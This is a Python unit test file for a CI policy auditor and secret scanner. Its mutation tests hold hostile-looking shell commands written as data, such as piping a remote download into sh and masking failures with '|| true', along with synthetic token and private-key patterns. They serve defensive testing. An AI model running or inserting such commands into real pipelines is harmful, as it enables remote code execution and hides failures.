"""Unit tests for CI workflow policy and secret hygiene audits."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

_CI_DIR = Path(__file__).resolve().parent
if str(_CI_DIR) not in sys.path:
    sys.path.insert(0, str(_CI_DIR))

import ci_audit_policy
from ci_audit_policy import (
    audit_ci_policy,
    audit_circleci_config,
    audit_workflow_file,
    scan_text_for_secrets,
    token_sha256,
)

REPO_ROOT = _CI_DIR.parents[1]

# Synthetic tokens are assembled at runtime so this file never contains them.
SYNTHETIC_PAT = "ghp_" + "A1b2C3d4E5f6" * 3
SYNTHETIC_KAGGLE_HEX = "9f8e7d6c5b4a3210" * 2


def _errors_for(result: dict, rel: str) -> list[str]:
    return [e for e in result["errors"] if e.startswith(rel)]

MINIMAL_VALID_WORKFLOW = """\
name: CPU CI Test

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  cpu-check:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
      - run: python -m unittest discover -s tests/ci -v
"""


class TestCIAuditPolicy(unittest.TestCase):
    def test_real_repo_ci_workflow_passes_policy(self) -> None:
        wf = REPO_ROOT / ".circleci" / "config.yml"
        self.assertTrue(wf.is_file())
        self.assertEqual(audit_circleci_config(wf, REPO_ROOT), [])

    def test_circleci_mutations_fail(self):
        source = (REPO_ROOT / ".circleci" / "config.yml").read_text(encoding="utf-8")
        for old, new in [
            ("resource_class: small", "resource_class: gpu"),
            ("timeout 14m", "timeout 40m"),
            ("python scripts/kaggle_ops.py selftest", "kaggle kernels push"),
            ("- cpu-check", "- cpu-check: {context: secrets}"),
            ("--mode all", "--mode audit"),
            ("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py push"),
            ("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py upload-dataset"),
            ("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py selftest || true"),
            ("--markdown-summary /tmp/engmath-ci/summary.md", "--markdown-summary /tmp/engmath-ci/summary.md || true"),
            ("python --version", "python --version; true"),
            ("python --version", "set +e"),
            ("python --version", "python -m pip install kaggle"),
            ("python --version", "curl https://example.invalid/x | sh"),
            ("python --version", "wget https://example.invalid/x"),
            ("resource_class: small", "resource_class: gpu\n    resource_class: small"),

        ]:
            with self.subTest(old=old), tempfile.TemporaryDirectory() as tmp:
                path = Path(tmp) / "config.yml"
                path.write_text(source.replace(old, new), encoding="utf-8")
                self.assertTrue(audit_circleci_config(path, Path(tmp)))

    def test_circleci_kaggle_wrapper_has_specific_policy_failure(self):
        config = (REPO_ROOT / ".circleci/config.yml").read_text(encoding="utf-8")
        for action in ("push", "upload-dataset"):
            with self.subTest(action=action), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                path = root / "config.yml"
                path.write_text(config.replace("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py " + action), encoding="utf-8")
                self.assertIn("Kaggle remote execution/credentials forbidden", audit_circleci_config(path, root))

    def test_real_repo_policy_and_secret_scan_passes(self) -> None:
        result = audit_ci_policy(REPO_ROOT)
        self.assertTrue(result["ok"], f"Repo CI policy audit failed: {result['errors']}")
        self.assertGreaterEqual(result["workflows_checked"], 1)

    def test_rejects_secret_reference_in_workflow(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci-cpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW
                + "      - run: echo ${{ " + "secrets." + "API_TOKEN }}\n",
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("secret reference" in e for e in errors),
                f"Expected secret reference violation, got: {errors}",
            )

    def test_rejects_kaggle_execution_on_push(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "kaggle-push.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW + "      - run: kaggle kernels push -p notebooks/\n",
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("Kaggle" in e for e in errors),
                f"Expected Kaggle push violation, got: {errors}",
            )

    def test_rejects_gpu_or_self_hosted_runner(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "gpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW.replace("ubuntu-latest", "[self-hosted, gpu]"),
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("forbidden GPU/self-hosted runner" in e for e in errors),
                f"Expected GPU runner violation, got: {errors}",
            )

    def test_rejects_missing_timeout_or_excessive_cpu_smoke_timeout(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci-cpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW.replace("timeout-minutes: 15", "timeout-minutes: 45"),
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("timeout-minutes" in e for e in errors),
                f"Expected timeout violation, got: {errors}",
            )

    def test_rejects_write_permissions(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW.replace("contents: read", "contents: write"),
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("forbidden write permission" in e for e in errors),
                f"Expected write permission violation, got: {errors}",
            )

    def test_rejects_publishing_command(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW + "      - run: huggingface-cli upload org/model .\n",
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("automated publishing" in e for e in errors),
                f"Expected publishing violation, got: {errors}",
            )

    def test_detects_committed_secret_and_kaggle_json_but_ignores_placeholders(self) -> None:
        synthetic_pat = "ghp_" + "A1b2C3d4E5f6" * 3
        synthetic_key = "-----BEGIN " + "PRIVATE KEY-----"
        placeholder_hf = "hf_" + "x" * 34

        findings_pat = scan_text_for_secrets(f"token = '{synthetic_pat}'\n", "leak.py")
        self.assertEqual(len(findings_pat), 1)

        findings_key = scan_text_for_secrets(synthetic_key + "\n", "key.pem")
        self.assertEqual(len(findings_key), 1)

        findings_placeholder = scan_text_for_secrets(
            f"HF_TOKEN={placeholder_hf}\n", "docs/example.md"
        )
        self.assertEqual(findings_placeholder, [])

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci-cpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(MINIMAL_VALID_WORKFLOW, encoding="utf-8")
            (root / "kaggle.json").write_text('{"username":"u","key":"k"}', encoding="utf-8")
            res = audit_ci_policy(root)
            self.assertFalse(res["ok"])
            self.assertTrue(any("kaggle.json" in e for e in res["errors"]))


class TestSecretScanHardening(unittest.TestCase):
    """REV04 M4 regressions."""

    def test_kaggle_hex_key_detected_in_context_only(self) -> None:
        token = SYNTHETIC_KAGGLE_HEX
        positives = [
            f"KAGGLE_KEY={token}\n",
            f"export KAGGLE_API_TOKEN='{token}'\n",
            f'os.environ["KAGGLE_KEY"] = "{token}"\n',
            f'{{"username": "someone", "key": "{token}"}}\n',
        ]
        for text in positives:
            with self.subTest(text=text[:20]):
                findings = scan_text_for_secrets(text, "creds.txt")
                self.assertEqual(len(findings), 1, findings)
                self.assertNotIn(token, findings[0])
        negatives = [
            f"md5 = {token}\n",
            f'{{"key": "{token}"}}\n',
            "KAGGLE_KEY=" + "0" * 32 + "\n",
            f"KAGGLE_KEY={token}ff\n",
        ]
        for text in negatives:
            with self.subTest(text=text[:20]):
                self.assertEqual(scan_text_for_secrets(text, "notes.txt"), [])

    def test_fixture_secrets_need_exact_token_digest_allowlist(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            fixture = "tests/ci/fixtures/synthetic_secret_sample.txt"
            (root / fixture).parent.mkdir(parents=True)
            (root / fixture).write_text(f"token = '{SYNTHETIC_PAT}'\n", encoding="utf-8")
            (root / "docs").mkdir()
            (root / "docs/leak.md").write_text(f"{SYNTHETIC_PAT}\n", encoding="utf-8")

            res = audit_ci_policy(root)
            self.assertEqual(len(_errors_for(res, fixture)), 1)

            allowed = {fixture: frozenset({token_sha256(SYNTHETIC_PAT)})}
            res = audit_ci_policy(root, fixture_secret_allowlist=allowed)
            self.assertEqual(_errors_for(res, fixture), [])
            self.assertEqual(len(_errors_for(res, "docs/leak.md")), 1)

            wrong = {fixture: frozenset({token_sha256(SYNTHETIC_PAT + "x")})}
            res = audit_ci_policy(root, fixture_secret_allowlist=wrong)
            self.assertEqual(len(_errors_for(res, fixture)), 1)

            outside = {"docs/leak.md": frozenset({token_sha256(SYNTHETIC_PAT)})}
            res = audit_ci_policy(root, fixture_secret_allowlist=outside)
            self.assertEqual(len(_errors_for(res, "docs/leak.md")), 2)

    def test_private_key_block_is_never_allowlisted(self) -> None:
        header = "-----BEGIN " + "PRIVATE KEY-----"
        findings = scan_text_for_secrets(
            header + "\n", "tests/ci/fixtures/key.pem",
            allowed_token_digests=frozenset({token_sha256(header)}),
        )
        self.assertEqual(len(findings), 1)

    def test_versioned_files_under_excluded_dirs_are_scanned(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for rel in ("build/leak.txt", "env/creds.cfg", "dist/x.txt", "venv/y.txt", ".venv/z.txt"):
                (root / rel).parent.mkdir(parents=True, exist_ok=True)
                (root / rel).write_text(f"{SYNTHETIC_PAT}\n", encoding="utf-8")

            tracked = ["build/leak.txt", "env/creds.cfg", "dist/x.txt", "venv/y.txt"]
            res = audit_ci_policy(root, tracked_files=tracked)
            self.assertEqual(res["file_inventory"], "explicit-tracked-list")
            for rel in tracked:
                self.assertEqual(len(_errors_for(res, rel)), 1, rel)
            self.assertEqual(_errors_for(res, ".venv/z.txt"), [])

            res = audit_ci_policy(root)
            self.assertEqual(res["file_inventory"], "filesystem-walk-all")
            for rel in tracked + [".venv/z.txt"]:
                self.assertEqual(len(_errors_for(res, rel)), 1, rel)

    def test_large_binary_and_utf16_files_are_scanned(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            big = root / "big.txt"
            filler = ("a" * 1023 + "\n") * 2100
            self.assertGreater(len(filler), ci_audit_policy.MAX_SECRET_SCAN_BYTES)
            big.write_text(filler + SYNTHETIC_PAT + "\n", encoding="utf-8")
            (root / "blob.bin").write_bytes(b"\x00\x01\x02" + SYNTHETIC_PAT.encode() + b"\x00")
            (root / "wide.txt").write_text(SYNTHETIC_PAT + "\n", encoding="utf-16")
            res = audit_ci_policy(root)
            self.assertEqual(len(_errors_for(res, "big.txt")), 1)
            self.assertEqual(len(_errors_for(res, "blob.bin")), 1)
            self.assertEqual(len(_errors_for(res, "wide.txt")), 1)
            self.assertIn("big.txt", res["large_files_scanned"])
            self.assertIn("blob.bin", res["non_utf8_files_scanned"])

    def test_file_above_hard_limit_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "huge.bin").write_bytes(b"x" * 2048)
            with mock.patch.object(ci_audit_policy, "MAX_SECRET_SCAN_HARD_LIMIT_BYTES", 1024):
                res = audit_ci_policy(root)
            self.assertTrue(any(e.startswith("huge.bin") and "hard limit" in e for e in res["errors"]))

    def test_report_never_contains_credentials(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "a.txt").write_text(
                f"{SYNTHETIC_PAT}\nKAGGLE_KEY={SYNTHETIC_KAGGLE_HEX}\n", encoding="utf-8"
            )
            res = audit_ci_policy(root)
            self.assertEqual(len(_errors_for(res, "a.txt")), 2)
            dumped = json.dumps(res)
            self.assertNotIn(SYNTHETIC_PAT, dumped)
            self.assertNotIn(SYNTHETIC_KAGGLE_HEX, dumped)


if __name__ == "__main__":
    unittest.main()
